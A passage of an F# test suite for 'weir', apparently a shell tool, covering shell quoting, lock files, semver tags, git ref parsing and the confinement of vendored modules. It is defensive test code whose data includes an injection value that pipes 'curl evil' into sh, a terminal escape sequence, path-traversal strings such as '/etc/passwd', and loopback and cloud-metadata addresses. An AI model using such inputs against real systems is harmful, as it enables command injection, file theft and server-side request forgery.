                    | None -> failtest "the refusal that names the owner and the command to regenerate it"
                    | Some m ->
                        let word = m.Substring(m.IndexOf "weir sig add " + "weir sig add ".Length)
                        Expect.equal word (Weir.Contracts.shellWord name) "the name goes through the one quoting helper"

                        // pasted, the command gets the name as its one argument
                        let psi = System.Diagnostics.ProcessStartInfo("/bin/sh")
                        psi.ArgumentList.Add "-c"
                        psi.ArgumentList.Add("printf '%s|' " + word)
                        psi.RedirectStandardOutput <- true
                        use p = System.Diagnostics.Process.Start psi
                        let echoed = p.StandardOutput.ReadToEnd()
                        p.WaitForExit()

                        Expect.equal echoed (name + "|") "one argument, every character of it"
                        Expect.isFalse (System.IO.File.Exists marker) "and nothing in the name ran"
                finally
                    System.IO.Directory.Delete(dir, true)
        }
        test "a lock field in a suggested command is one shell word [D:lock-print-sanitize]" {
            Expect.equal (Weir.Contracts.shellWord "semver") "semver" "a plain name stays bare"

            Expect.equal
                (Weir.Contracts.shellWord "https://example.com/a_b/m.weir")
                "https://example.com/a_b/m.weir"
                "so does a plain URL"

            Expect.equal (Weir.Contracts.shellWord "") "''" "an empty word is quoted"

            Expect.equal
                (Weir.Contracts.shellWord "m;curl${IFS}evil|sh")
                "'m;curl${IFS}evil|sh'"
                "shell syntax is quoted whole"

            Expect.equal (Weir.Contracts.shellWord "a'b") "'a'\\''b'" "a quote cannot close the word"

            Expect.isFalse
                ((Weir.Contracts.shellWord "a\x1b]52;c\x07b").Contains "\x1b")
                "and a control byte shows visibly"
        }
        test "list rows: one kind or all, sorted, aligned, a commit shortened" {
            let sigE = {
                entry "sig" "git" "generated:help" "sigs/git.weir" with
                    Version = Some "git version 2.47.0\nextra"
            }

            let all = [ libTree; sigE; { libLeaf with Source = Some "test" } ]

            Expect.equal
                (Weir.Contracts.listRows (Some "module") all)
                [ "module  ci  0123456  ci"; "module  t   0123456  test" ]
                "modules only"

            Expect.equal
                (Weir.Contracts.listRows None all |> List.last)
                "sig     git  git version 2.47.0  generated:help"
                "a signature stands at its recorded version's first line"

            Expect.isEmpty (Weir.Contracts.listRows (Some "schema") all) "no schema"
        }
        test "remove deletes the files and the entry together, and names a miss" {
            withDir (fun dir ->
                let file (rel: string) =
                    let p = System.IO.Path.Combine(dir, rel)
                    System.IO.Directory.CreateDirectory(System.IO.Path.GetDirectoryName p) |> ignore
                    System.IO.File.WriteAllText(p, "module\n")
                    p

                let leaf = file "modules/t.weir"
                let entryFile = file "modules/ci/ci.weir"
                let part = file "modules/ci/ci/github.weir"
                Weir.Contracts.writeLock dir [ libLeaf; libTree ]

                Expect.equal (Weir.Contracts.removeEntry dir "module" "ci") (Ok "removed module ci") "the closure"
                Expect.isFalse (System.IO.File.Exists entryFile || System.IO.File.Exists part) "its files are gone"

                Expect.isFalse
                    (System.IO.Directory.Exists(System.IO.Path.Combine(dir, "modules/ci")))
                    "and its directory"

                Expect.isTrue (System.IO.File.Exists leaf) "the other module is untouched"

                match Weir.Contracts.readLock dir with
                | Ok [ only ] -> Expect.equal only.Name "t" "one entry left"
                | other -> failtestf "unexpected lock: %A" other

                match Weir.Contracts.removeEntry dir "module" "tt" with
                | Error e -> Expect.stringContains e "no module 'tt' in the lock" "a miss is named"
                | Ok _ -> failtest "removing a module that is not there must fail"

                Expect.equal (Weir.Contracts.removeEntry dir "module" "t") (Ok "removed module t") "the single file"
                Expect.isFalse (System.IO.File.Exists leaf) "gone")
        }
        test "remove in a read-only directory is a refusal naming the file, the entry kept" {
            if not (System.OperatingSystem.IsWindows()) then
                withDir (fun dir ->
                    let mods = System.IO.Path.Combine(dir, "modules")
                    System.IO.Directory.CreateDirectory mods |> ignore
                    let leaf = System.IO.Path.Combine(mods, "t.weir")
                    System.IO.File.WriteAllText(leaf, "module\n")
                    Weir.Contracts.writeLock dir [ libLeaf ]

                    let ro = System.IO.UnixFileMode.UserRead ||| System.IO.UnixFileMode.UserExecute

                    System.IO.File.SetUnixFileMode(mods, ro)

                    try
                        // a privileged user deletes regardless: nothing to observe
                        if System.Environment.UserName <> "root" then
                            Expect.equal
                                (Weir.Contracts.removeEntry dir "module" "t")
                                (Error $"cannot remove '{leaf}': permission denied")
                                "a refusal, not an exception"

                            match Weir.Contracts.readLock dir with
                            | Ok [ only ] -> Expect.equal only.Name "t" "the entry stays"
                            | other -> failtestf "unexpected lock: %A" other
                    finally
                        System.IO.File.SetUnixFileMode(mods, ro ||| System.IO.UnixFileMode.UserWrite))
        }
    ]

let libSpecTests =
    // [D:lib-short-name]: the bare-name expansion is pure — every arm
    // pinned here; the host chain behind it is the live e2e probe's.
    // The tag is optional and per module [D:lib-module-tags]
    let expand spec =
        match Weir.Contracts.libSpec spec with
        | Ok(Some l) -> l
        | Ok None -> failtest $"'{spec}' must expand, not pass through"
        | Error e -> failtest $"'{spec}' must expand: {e}"

    let refuse spec =
        match Weir.Contracts.libSpec spec with
        | Error e -> e
        | Ok _ -> failtest $"'{spec}' must refuse"

    let passes spec =
        match Weir.Contracts.libSpec spec with
        | Ok None -> ()
        | Ok(Some l) -> failtest $"'{spec}' must pass through, not expand to {l.Name}"
        | Error e -> failtest $"'{spec}' must pass through, not refuse: {e}"

    let sha = String.replicate 40 "a"

    testList "lib short name [D:lib-short-name] [D:lib-module-tags]" [
        test "the three spellings: a bare name, a version, a full sha" {
            Expect.equal (expand "semver") { Name = "semver"; Tag = None } "bare: the resolver picks the latest"
            Expect.equal (expand "semver@v0.1.0") { Name = "semver"; Tag = Some "v0.1.0" } "the version as typed"
            Expect.equal (expand $"semver@{sha}") { Name = "semver"; Tag = Some sha } "a sha passes through"
            Expect.equal (expand "a_b2@v1.0.0").Name "a_b2" "underscores and digits are name characters"
        }
        test "the source the resolver builds names the per-module tag" {
            Expect.equal
                (Weir.Contracts.libSource "semver" "semver/v0.1.0")
                "github.com/weir-shell/lib//modules/semver.weir@semver/v0.1.0"
                "the shorthand at the tag"
        }
        test "a trailing empty @ refuses naming both spellings" {
            let e = refuse "semver@"
            Expect.stringContains e "has nothing after the @" "the refusal"
            Expect.stringContains e "weir module add semver)" "the bare spelling"
            Expect.stringContains e "weir module add semver@v0.1.0" "the pinned spelling"
        }
        test "a version without its v refuses naming the tag" {
            let e = refuse "semver@0.1.0"
            Expect.stringContains e "without its v" "the refusal"
            Expect.stringContains e "the tag is semver/v0.1.0" "the tag"
            Expect.stringContains e "weir module add semver@v0.1.0" "the spelling"
            Expect.stringContains (refuse "semver@1.0.0-rc.1+b") "semver@v1.0.0-rc.1+b" "a prerelease too"
        }
        test "a name that cannot be a file and an alias refuses" {
            for spec in [ "semver.weir@v1"; "my-mod@v1"; "@v1"; "1x@v1"; "my-mod" ] do
                Expect.stringContains (refuse spec) "is not a library module name" $"{spec}: the refusal"
        }
        test "every spec with a / or : passes through untouched — the long grammar's teaches stand" {
            for spec in
                [
                    "github.com/acme/lib//x.weir@v1"
                    "https://h/x.weir"
                    "weir:semver"
                    "./x.weir"
                    "sr.ht/a/b//x@v1"
                ] do
                passes spec
        }
        test "an expansion never re-expands" { passes (Weir.Contracts.libSource "semver" "semver/v0.1.0") }
    ]

let semverTagTests =
    // [D:lib-module-tags]: semver precedence in weir's own code — pinned to
    // the spec's ordered example sequence (semver.org §11) — and the pick
    // over a ref listing
    let key v =
        match Weir.Contracts.semverKey v with
        | Some k -> k
        | None -> failtest $"'{v}' must parse"

    let shaA = String.replicate 40 "a"
    let shaB = String.replicate 40 "b"
    let shaC = String.replicate 40 "c"
    let shaD = String.replicate 40 "d"

    testList "library module tags [D:lib-module-tags]" [
        test "semverKey: core, prerelease, build dropped" {
            Expect.equal (key "1.2.3") (1, 2, 3, None) "core"
            Expect.equal (key "1.0.0-alpha.1") (1, 0, 0, Some "alpha.1") "prerelease"
            Expect.equal (key "1.0.0+20130313144700") (1, 0, 0, None) "build dropped"
            Expect.equal (key "1.0.0-beta+exp.sha.5114f85") (1, 0, 0, Some "beta") "both"
            Expect.equal (key "0.0.0") (0, 0, 0, None) "zeros"
        }
        test "semverKey: not a version" {
            for v in
                [
                    "v1.0.0"
                    "1.0"
                    "01.0.0"
                    "1.0.0-"
                    "1.0.0-01"
                    "1.0.0-a..b"
                    "1.0.0 "
                    ""
                    "main"
                    "99999999999.0.0"
                ] do
                Expect.equal (Weir.Contracts.semverKey v) None $"'{v}' is not a version"
        }
        test "semverCompare: the spec's example sequences, in order" {
            let seq1 = [
                "1.0.0-alpha"
                "1.0.0-alpha.1"
                "1.0.0-alpha.beta"
                "1.0.0-beta"
                "1.0.0-beta.2"
                "1.0.0-beta.11"
                "1.0.0-rc.1"
                "1.0.0"
            ]

            let seq2 = [ "1.0.0"; "2.0.0"; "2.1.0"; "2.1.1" ]

            for s in [ seq1; seq2 ] do
                for a, b in List.pairwise s do
                    Expect.isLessThan (Weir.Contracts.semverCompare (key a) (key b)) 0 $"{a} < {b}"
                    Expect.isGreaterThan (Weir.Contracts.semverCompare (key b) (key a)) 0 $"{b} > {a}"

                let shuffled =
                    s
                    |> List.rev
                    |> List.sortWith (fun a b -> Weir.Contracts.semverCompare (key a) (key b))

                Expect.equal shuffled s "sorts into the spec's order"

            Expect.equal (Weir.Contracts.semverCompare (key "1.0.0+a") (key "1.0.0+b")) 0 "build metadata is ignored"
            Expect.equal (Weir.Contracts.semverCompare (key "1.0.0-rc.1") (key "1.0.0-rc.1")) 0 "equal"
        }
        test "latestModuleTag: the highest stable tag of the named module" {
            let refs = [
                shaA, "HEAD"
                shaA, "refs/heads/main"
                shaB, "refs/tags/semver/v0.1.0"
                shaC, "refs/tags/semver/v0.2.0"
                shaD, "refs/tags/semver/v0.10.0"
                shaA, "refs/tags/yaml/v3.0.0"
                shaA, "refs/tags/v0.1.0"
            ]

            Expect.equal
                (Weir.Contracts.latestModuleTag refs "semver")
                (Some("semver/v0.10.0", shaD))
                "numeric, not lexical"

            Expect.equal
                (Weir.Contracts.latestModuleTag refs "yaml")
                (Some("yaml/v3.0.0", shaA))
                "another module's tags are its own"

            Expect.equal (Weir.Contracts.latestModuleTag refs "retry") None "no tag for the module"
            Expect.equal (Weir.Contracts.latestModuleTag refs "v0") None "a repo-wide tag belongs to no module"
        }
        test "latestModuleTag: a prerelease is skipped while a stable tag exists, else the highest prerelease" {
            let refs = [
                shaB, "refs/tags/semver/v1.0.0"
                shaC, "refs/tags/semver/v2.0.0-rc.1"
                shaD, "refs/tags/semver/v2.0.0-beta.11"
            ]

            Expect.equal
                (Weir.Contracts.latestModuleTag refs "semver")
                (Some("semver/v1.0.0", shaB))
                "stable wins over a higher prerelease"

            Expect.equal
                (Weir.Contracts.latestModuleTag
                    (refs |> List.filter (fun (_, r) -> r <> "refs/tags/semver/v1.0.0"))
                    "semver")
                (Some("semver/v2.0.0-rc.1", shaC))
                "nothing stable: the highest prerelease"
        }
        test "latestModuleTag: the peeled commit of an annotated tag is preferred; a non-version tag is no candidate" {
            let refs = [
                shaB, "refs/tags/semver/v0.1.0"
                shaC, "refs/tags/semver/v0.1.0^{}"
                shaA, "refs/tags/semver/vnext"
                shaA, "refs/tags/semver/v01.0.0"
                shaD, "refs/tags/semver/latest"
            ]

            Expect.equal (Weir.Contracts.latestModuleTag refs "semver") (Some("semver/v0.1.0", shaC)) "peeled"

            Expect.equal
                (Weir.Contracts.latestModuleTag (refs |> List.filter (fun (_, r) -> not (r.EndsWith "^{}"))) "semver")
                (Some("semver/v0.1.0", shaB))
                "a lightweight tag"

            Expect.equal (Weir.Contracts.latestModuleTag [] "semver") None "an empty listing"
        }
    ]

let refListingTests =
    // [D:ref-resolve-smart-http]: the ref→sha step is a pure parse of
    // git's own advertisement plus a pure pick — every arm pinned here;
    // the fetch behind it is the live e2e probe's
    let pkt (s: string) =
        let body = System.Text.Encoding.UTF8.GetBytes(s + "\n")

        System.Text.Encoding.ASCII.GetBytes(sprintf "%04x" (body.Length + 4))
        |> Array.append
        <| body

    let adv (lines: string list) =
        Array.concat (
            [ pkt "# service=git-upload-pack"; System.Text.Encoding.ASCII.GetBytes "0000" ]
            @ (lines |> List.map pkt)
            @ [ System.Text.Encoding.ASCII.GetBytes "0000" ]
        )

    let shaA = String.replicate 40 "a"
    let shaB = String.replicate 40 "b"
    let shaC = String.replicate 40 "c"

    let parse bytes =
        match Weir.Contracts.parseRefListing bytes with
        | Ok refs -> refs
        | Error e -> failtest $"must parse: {e}"

    testList "ref listing [D:ref-resolve-smart-http]" [
        test "the GitHub shape: service line, flush, HEAD with its NUL capability list, heads and tags" {
            let refs =
                parse (
                    adv [
                        shaA
                        + " HEAD\000multi_ack thin-pack side-band symref=HEAD:refs/heads/main agent=git/github"
                        shaA + " refs/heads/main"
                        shaB + " refs/heads/feat/lib"
                        shaC + " refs/tags/v0.1.0"
                    ]
                )

            Expect.equal
                refs
                [
                    shaA, "HEAD"
                    shaA, "refs/heads/main"
                    shaB, "refs/heads/feat/lib"
                    shaC, "refs/tags/v0.1.0"
                ]
                "sha/refname pairs, the capabilities dropped"
        }
        test "an annotated tag lists the tag object and its peeled commit" {
            let refs =
                parse (adv [ shaA + " HEAD\000caps"; shaB + " refs/tags/v1"; shaC + " refs/tags/v1^{}" ])

            Expect.equal refs [ shaA, "HEAD"; shaB, "refs/tags/v1"; shaC, "refs/tags/v1^{}" ] "both lines kept"
        }
        test "a flush-only body lists nothing" {
            Expect.equal (parse (System.Text.Encoding.ASCII.GetBytes "0000")) [] "no refs"
            Expect.equal (parse [||]) [] "empty"
        }
        test "garbage is not an advertisement" {
            for body in
                [
                    System.Text.Encoding.UTF8.GetBytes "<!DOCTYPE html><html>…"
                    System.Text.Encoding.ASCII.GetBytes "0010abc"
                    System.Text.Encoding.ASCII.GetBytes("0040" + shaA)
                    adv [ "not a sha at all, just prose" ]
                    adv [ shaA + "refs/heads/nospace" ]
                ] do
                match Weir.Contracts.parseRefListing body with
                | Error _ -> ()
                | Ok refs -> failtest $"'{System.Text.Encoding.UTF8.GetString body}' must refuse, got {refs}"
        }
        test "pick: the peeled commit beats the tag object beats the branch" {
            let refs = [
                shaA, "refs/heads/v1"
                shaB, "refs/tags/v1"
                shaC, "refs/tags/v1^{}"
                shaA, "refs/heads/main"
            ]

            Expect.equal (Weir.Contracts.pickRef refs "v1") (Some shaC) "peeled"

            Expect.equal
                (Weir.Contracts.pickRef (refs |> List.filter (fun (_, n) -> n <> "refs/tags/v1^{}")) "v1")
                (Some shaB)
                "the tag object (a lightweight tag)"

            Expect.equal (Weir.Contracts.pickRef [ shaA, "refs/heads/v1" ] "v1") (Some shaA) "the branch"
            Expect.equal (Weir.Contracts.pickRef refs "main") (Some shaA) "a branch by name"
        }
        test "pick: a full 40-hex sha is its own answer, with or without a listing; a missing name is None" {
            Expect.equal (Weir.Contracts.pickRef [] shaB) (Some shaB) "no listing needed"
            Expect.equal (Weir.Contracts.pickRef [ shaA, "refs/heads/main" ] shaB) (Some shaB) "not looked up"
            Expect.equal (Weir.Contracts.pickRef [ shaA, "refs/heads/main" ] "v0") None "missing"
            Expect.equal (Weir.Contracts.pickRef [] "0123abcd") None "a sha prefix is not a ref"
        }
    ]

let vendorClosureTests =
    // [D:add-module-closure]: the closure walk, its refusals, the layout,
    // the lock round-trip, per-file confinement and weir: resolution order
    let fetchFrom (files: (string * string) list) =
        let m = Map.ofList files

        fun (p: string) ->
            match Map.tryFind p m with
            | Some t -> Ok(System.Text.Encoding.UTF8.GetBytes(t: string))
            | None -> Error $"{p} answered 404"

    let modText name (imports: string list) =
        String.concat
            "\n"
            ([ $"module {name}"; "" ]
             @ imports
             @ [ ""; "/// x"; "pub let f (x: int) : int = x" ])

    let sha (c: char) = System.String(c, 64)

    let closureEntry (files: (string * string) list) : Weir.Contracts.LockEntry = {
        Kind = "module"
        Name = "m"
        Url = "http://h/r/"
        Sha256 = Weir.Contracts.treeHash files
        Path = "modules/m"
        Version = None
        Closure =
            Some {
                Commit = Some(System.String('c', 40))
                Entry = fst files.Head
                Files = files
            }
        Source = None
    }

    testList "vendor closure [D:add-module-closure]" [
        test "the walk follows relative imports at every spelling, dedups a diamond, entry first" {
            let fetch =
                fetchFrom [
                    "s/entry.weir",
                    modText "Entry" [
                        "import \"./lib/a.weir\" as A"
                        "import \"lib/sub/b.weir\" as B"
                        "import \"sibnoext\" as S"
                    ]
                    "s/lib/a.weir", modText "A" []
                    "s/lib/sub/b.weir", modText "B" [ "import \"../a.weir\" as A"; "import \"./../../sibnoext\" as S" ]
                    "s/sibnoext", modText "Sib" []
                ]

            match Weir.ModuleLoader.walkVendorClosure fetch "s/entry.weir" with
            | Ok files ->
                Expect.equal
                    (files |> List.map fst)
                    [ "s/entry.weir"; "s/lib/a.weir"; "s/lib/sub/b.weir"; "s/sibnoext" ]
                    "every relative spelling joins, each file once, entry first"
            | Error e -> failtest e
        }
        test "--path: the raw URL is the root, the entry joins it; without --path a `//` URL stays verbatim" {
            match Weir.Contracts.resolveModuleSpec "https://h/base" (Some "lib/x.weir") with
            | Ok s ->
                Expect.equal s.Root (Some("https://h/base/", "lib/x.weir")) "the root gains its trailing /"
                Expect.equal s.Url "https://h/base/lib/x.weir" "the entry's URL"
            | Error e -> failtest e

            match Weir.Contracts.resolveModuleSpec "https://h/base/" (Some "a/../lib/x.weir") with
            | Ok s ->
                Expect.equal s.Root (Some("https://h/base/", "a/../lib/x.weir")) "a `..` that stays inside is fine"
            | Error e -> failtest e

            match Weir.Contracts.resolveModuleSpec "https://s3.h/team//lib/retry.weir" None with
            | Ok s ->
                Expect.equal s.Url "https://s3.h/team//lib/retry.weir" "fetched verbatim"
                Expect.isNone s.Root "never split"
            | Error e -> failtest e
        }
        test "--path refuses the shorthand, empty, absolute, escaping, the root itself, and a root with ? or #" {
            let cases = [
                "github.com/o/r//x.weir@v1", "x.weir", "the shorthand already carries the path"
                "https://h/b/", "", "--path is empty"
                "https://h/b/", "/etc/x.weir", "is absolute"
                "https://h/b/", "C:/x.weir", "is absolute"
                "https://h/b/", "../x.weir", "climbs above the root URL"
                "https://h/b/", "lib/../../x.weir", "climbs above the root URL"
                "https://h/b/", "lib/..", "names the root itself"
                "https://h/b/?sig=1", "x.weir", "without a query or fragment"
                "https://h/b/#f", "x.weir", "without a query or fragment"
            ]

            for spec, p, want in cases do
                match Weir.Contracts.resolveModuleSpec spec (Some p) with
                | Ok _ -> failtest $"{spec} --path {p} must refuse"
                | Error e -> Expect.stringContains e want $"{spec} --path {p}"
        }
        test "a leaf walks to itself" {
            match Weir.ModuleLoader.walkVendorClosure (fetchFrom [ "x.weir", modText "X" [] ]) "x.weir" with
            | Ok [ ("x.weir", _) ] -> ()
            | other -> failtest $"{other}"
        }
        test "a weir: import, an absolute path and a root escape refuse, located at file:line:col" {
            let cases = [
                "import \"weir:other\" as O",
                [
                    "lib/e.weir:3:8"
                    "a weir: import inside a vendored module"
                    "current boundary, not a refusal"
                ]
                "import \"/etc/x.weir\" as O", [ "lib/e.weir:3:8"; "imports the absolute path '/etc/x.weir'" ]
                "import \"C:/x.weir\" as O", [ "imports the absolute path" ]
                "import \"../../x.weir\" as O", [ "lib/e.weir:3:8"; "resolves outside the repo root" ]
            ]

            for imp, wants in cases do
                match
                    Weir.ModuleLoader.walkVendorClosure (fetchFrom [ "lib/e.weir", modText "E" [ imp ] ]) "lib/e.weir"
                with
                | Ok _ -> failtest $"{imp} must refuse"
                | Error e ->
                    for w in wants do
                        Expect.stringContains e w imp
        }
        test "a missing import names the importing site; the entry spec cannot escape" {
            match
                Weir.ModuleLoader.walkVendorClosure
                    (fetchFrom [ "e.weir", modText "E" [ "import \"./gone.weir\" as G" ] ])
                    "e.weir"
            with
            | Error e ->
                Expect.stringContains e "gone.weir (imported at e.weir:3:8)" e
                Expect.stringContains e "404" e
            | Ok _ -> failtest "a missing import must refuse"

            match Weir.ModuleLoader.walkVendorClosure (fetchFrom []) "../x.weir" with
            | Error e -> Expect.stringContains e "not a file inside the repo" e
            | Ok _ -> failtest "an escaping entry must refuse"
        }
        test "a cycle walks once per file (the loader names it at validation)" {
            let fetch =
                fetchFrom [
                    "a.weir", modText "A" [ "import \"./b.weir\" as B" ]
                    "b.weir", modText "B" [ "import \"./a.weir\" as A" ]
                ]

            match Weir.ModuleLoader.walkVendorClosure fetch "a.weir" with
            | Ok files -> Expect.equal (files |> List.map fst) [ "a.weir"; "b.weir" ] "each once"
            | Error e -> failtest e
        }
        test "the layout mirrors the repo under the common ancestor directory" {
            Expect.equal
                (Weir.ModuleLoader.closureAncestor [
                    "starship/starship.weir"
                    "starship/lib/a.weir"
                    "starship/lib/mods/b.weir"
                ])
                "starship/"
                "the port"

            Expect.equal
                (Weir.ModuleLoader.closureAncestor [ "lib/mods/x.weir"; "util.weir" ])
                ""
                "an import above the entry"

            Expect.equal (Weir.ModuleLoader.closureAncestor [ "a/b/x.weir"; "a/b/c/y.weir" ]) "a/b/" "deep"
        }
        test "validation loads the closure: a module purity violation in a lib file names that file" {
            withTempDir "weir-closure-check" (fun dir ->
                System.IO.Directory.CreateDirectory(System.IO.Path.Combine(dir, "lib"))
                |> ignore

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "e.weir"),
                    modText "E" [ "import \"./lib/a.weir\" as A" ]
                )

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "lib", "a.weir"),
                    "module A\n\nlet now = ls\n\nprint \"x\"\n"
                )

                match Weir.ModuleLoader.checkVendoredClosure dir "e.weir" with
                | Ok n -> failtest $"a command in a lib must refuse ({n})"
                | Error e -> Expect.stringContains e "a.weir" e

                System.IO.File.WriteAllText(System.IO.Path.Combine(dir, "lib", "a.weir"), modText "A" [])

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "e.weir"),
                    "module E\n\nimport \"./lib/a.weir\" as A\n\n/// y\npub let g (x: int) : int = A.f x\n"
                )

                match Weir.ModuleLoader.checkVendoredClosure dir "e.weir" with
                | Ok n -> Expect.equal n 1 "the entry's member count"
                | Error e -> failtest e)
        }
        test "a closure entry round-trips through the lock at schemaVersion 2; leaf-only stays 1" {
            withTempDir "weir-closure-lock" (fun dir ->
                let files = [ "entry.weir", sha 'a'; "lib/a.weir", sha 'b' ]

                let leaf: Weir.Contracts.LockEntry = {
                    Kind = "module"
                    Name = "l"
                    Url = "http://h/l.weir"
                    Sha256 = sha 'd'
                    Path = "modules/l.weir"
                    Version = None
                    Closure = None
                    Source = None
                }

                Weir.Contracts.writeLock dir [ leaf ]
                let text1 = System.IO.File.ReadAllText(System.IO.Path.Combine(dir, "lock.json"))
                Expect.stringContains text1 "\"schemaVersion\": 1" "leaf-only"
                Expect.isFalse (text1.Contains "files") "no closure keys on a leaf"

                Weir.Contracts.writeLock dir [ leaf; closureEntry files ]
                let text2 = System.IO.File.ReadAllText(System.IO.Path.Combine(dir, "lock.json"))
                Expect.stringContains text2 "\"schemaVersion\": 2" "a closure writes 2"

                match Weir.Contracts.readLock dir with
                | Ok [ l; c ] ->
                    Expect.equal l leaf "the leaf reads back"
                    Expect.equal c (closureEntry files) "the closure reads back"
                | other -> failtest $"{other}"

                System.IO.File.WriteAllText(
                    System.IO.Path.Combine(dir, "lock.json"),
                    text2.Replace("\"schemaVersion\": 2", "\"schemaVersion\": 3")
                )

                match Weir.Contracts.readLock dir with
                | Error e -> Expect.stringContains e "newer than this weir understands" e
                | Ok _ -> failtest "3 must refuse"

                let bad = [
                    text2.Replace(sha 'b', "zz"), "\"sha256\" must be 64 hex digits"
                    text2.Replace("\"entry\": \"entry.weir\"", "\"entry\": \"nope.weir\""), "is not one of its files"
                    text2.Replace("\"path\": \"lib/a.weir\"", "\"path\": \"\""), "\"path\" must be a non-empty string"
                ]

                for t, want in bad do
                    System.IO.File.WriteAllText(System.IO.Path.Combine(dir, "lock.json"), t)

                    match Weir.Contracts.readLock dir with
                    | Error e -> Expect.stringContains e want want
                    | Ok _ -> failtest $"{want} must refuse")
        }
        test "a closure file's dest is confined to its own modules/<name>/" {
            withTempDir "weir-closure-confine" (fun wd ->
                let e = closureEntry [ "entry.weir", sha 'a' ]

                match Weir.Contracts.closureFileDest wd e "lib/a.weir" with
                | Ok d ->
                    Expect.equal
                        d
                        (System.IO.Path.GetFullPath(System.IO.Path.Combine(wd, "modules", "m", "lib", "a.weir")))
                        "benign"
                | Error e -> failtest e

                for hostile in [ "../other/x.weir"; "../../lock.json"; "/etc/passwd"; "a/../../m.weir" ] do
                    match Weir.Contracts.closureFileDest wd e hostile with
                    | Ok d -> failtest $"{hostile} must refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "module m" hostile

                if not (System.OperatingSystem.IsWindows()) then
                    let outside =
                        System.IO.Path.Combine(wd, "..", System.IO.Path.GetFileName wd + "-out")

                    System.IO.Directory.CreateDirectory outside |> ignore

                    System.IO.Directory.CreateDirectory(System.IO.Path.Combine(wd, "modules", "m"))
                    |> ignore

                    try
                        System.IO.Directory.CreateSymbolicLink(
                            System.IO.Path.Combine(wd, "modules", "m", "lib"),
                            outside
                        )
                        |> ignore

                        match Weir.Contracts.closureFileDest wd e "lib/a.weir" with
                        | Ok d -> failtest $"a symlinked dir out must refuse, got {d}"
                        | Error msg -> Expect.stringContains msg "escapes .weir/" msg
                    finally
                        System.IO.Directory.Delete(outside, true))
        }
        test "a link above a real directory is followed: a closure file through it is refused, and nothing is written" {
            if not (System.OperatingSystem.IsWindows()) then
                withTempDir "weir-closure-ancestor" (fun td ->
                    let wd = System.IO.Path.Combine(td, ".weir")
                    System.IO.Directory.CreateDirectory wd |> ignore

                    // <td>/m/sub is a real directory; through .weir/modules -> ..
                    // it is also .weir/modules/m/sub
                    System.IO.Directory.CreateDirectory(System.IO.Path.Combine(td, "m", "sub"))
                    |> ignore

                    System.IO.Directory.CreateSymbolicLink(System.IO.Path.Combine(wd, "modules"), "..")
                    |> ignore

                    let e = closureEntry [ "sub/f.weir", sha 'a' ]

                    match Weir.Contracts.closureFileDest wd e "sub/f.weir" with
                    | Ok d -> failtest $"a link above a real directory must refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "escapes .weir/" msg

                    let through = System.IO.Path.Combine(wd, "modules", "m", "sub", "f.weir")

                    match Weir.Contracts.writeConfined wd through [| 1uy |] with
                    | Ok() -> failtest "the write must refuse"
                    | Error _ -> ()

                    Expect.isFalse
                        (System.IO.File.Exists(System.IO.Path.Combine(td, "m", "sub", "f.weir")))
                        "nothing landed outside .weir/"

                    // a chain of links that never ends is an answer, not a wait
                    System.IO.Directory.CreateSymbolicLink(System.IO.Path.Combine(wd, "loop"), "loop")
                    |> ignore

                    match Weir.Contracts.confineRealUnder wd (System.IO.Path.Combine(wd, "loop", "x")) with
                    | Ok d -> failtest $"a link loop must refuse, got {d}"
                    | Error msg -> Expect.stringContains msg "too many symbolic links" msg

                    // a link that stays inside is still a path inside
                    System.IO.Directory.CreateDirectory(System.IO.Path.Combine(wd, "real"))
                    |> ignore

                    System.IO.Directory.CreateSymbolicLink(System.IO.Path.Combine(wd, "alias"), "real")
                    |> ignore

                    match Weir.Contracts.confineRealUnder wd (System.IO.Path.Combine(wd, "alias", "x")) with
                    | Ok _ -> ()
                    | Error msg -> failtest msg)
        }
        test "a path the platform cannot hold is refused by the walk, never thrown [D:lock-path-bounds]" {
            withTempDir "weir-nopath" (fun wd ->
                match Weir.Contracts.confineRealUnder wd (System.IO.Path.Combine(wd, "a\000b", "x")) with
                | Ok d -> failtest $"no such path can be held, got {d}"
                | Error msg -> Expect.stringContains msg "is not a path this platform takes" msg)
        }
        test "a lock's fetch is refused a non-public address, and says how to allow it [D:lock-fetch-public]" {
            for url in
                [
                    "http://127.0.0.1:9/x"
                    "http://[::1]:9/x"
                    "http://169.254.169.254/latest"
                    "http://10.0.0.8/x"
                ] do
                Expect.throws
                    (fun () -> Weir.Http.guardFetchHop Weir.Http.nonPublic url |> ignore)
                    $"{url} is judged as written"

            Weir.Http.guardFetchHop Weir.Http.nonPublic "http://93.184.216.34/x" |> ignore

            let saved = System.Environment.GetEnvironmentVariable "WEIR_FETCH_PRIVATE"

            try
                System.Environment.SetEnvironmentVariable("WEIR_FETCH_PRIVATE", null)

                match Weir.Contracts.fromLock false (fun () -> Weir.Contracts.fetchBytes "http://127.0.0.1:9/x") with
                | Ok _ -> failtest "nothing listens there"
                | Error e ->
                    Expect.stringContains e "127.0.0.1 is a loopback address" "refused before a connection"
                    Expect.stringContains e "--allow-private" "the way in is named"
                    Expect.stringContains e "WEIR_FETCH_PRIVATE" "both of them"

                for allowed, why in
                    [
                        (fun () ->
                            Weir.Contracts.fromLock true (fun () -> Weir.Contracts.fetchBytes "http://127.0.0.1:9/x")),
                        "the flag"
                        (fun () -> Weir.Contracts.fetchBytes "http://127.0.0.1:9/x"), "a fetch that is not a lock's"
                    ] do
                    match allowed () with
                    | Ok _ -> failtest "nothing listens there"
                    | Error e -> Expect.isFalse (e.Contains "--allow-private") $"{why}: the connection is tried ({e})"

                System.Environment.SetEnvironmentVariable("WEIR_FETCH_PRIVATE", "example.test, 127.0.0.1")

                match Weir.Contracts.fromLock false (fun () -> Weir.Contracts.fetchBytes "http://127.0.0.1:9/x") with
                | Ok _ -> failtest "nothing listens there"
                | Error e ->
                    Expect.isFalse (e.Contains "--allow-private") $"a listed host: the connection is tried ({e})"
            finally
                System.Environment.SetEnvironmentVariable("WEIR_FETCH_PRIVATE", saved)
        }
        test "a closure file is fetched under its entry's url, as the client reads the url [D:closure-url-under]" {
            let under = Weir.Contracts.urlUnder "http://h/lib/"

            for ok in
                [
                    "http://h/lib/a.weir"
                    "http://h/lib/sub/b.weir"
                    "http://h/lib/sub/../c.weir"
                ] do
                Expect.isTrue (under ok) ok

            for out in
                [
                    "http://h/lib/%2e%2e/%2e%2e/outside.weir"
